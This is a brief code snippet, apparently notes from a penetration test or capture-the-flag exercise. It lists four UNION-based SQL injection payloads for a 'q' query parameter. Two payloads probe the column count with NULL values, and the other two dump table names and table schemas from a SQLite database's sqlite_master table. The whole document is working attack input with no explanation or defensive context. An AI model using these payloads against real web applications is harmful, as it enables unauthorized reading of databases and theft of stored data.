```sql
q=')) UNION SELECT NULL,NULL,NULL,NULL,NULL-- -

q=') UNION SELECT NULL,NULL,NULL,NULL,NULL-- -

q=')) UNION SELECT name,2,3,4,5 FROM sqlite_master WHERE type='table'-- -

q=')) UNION SELECT sql,2,3,4,5 FROM sqlite_master WHERE type='table'-- -
```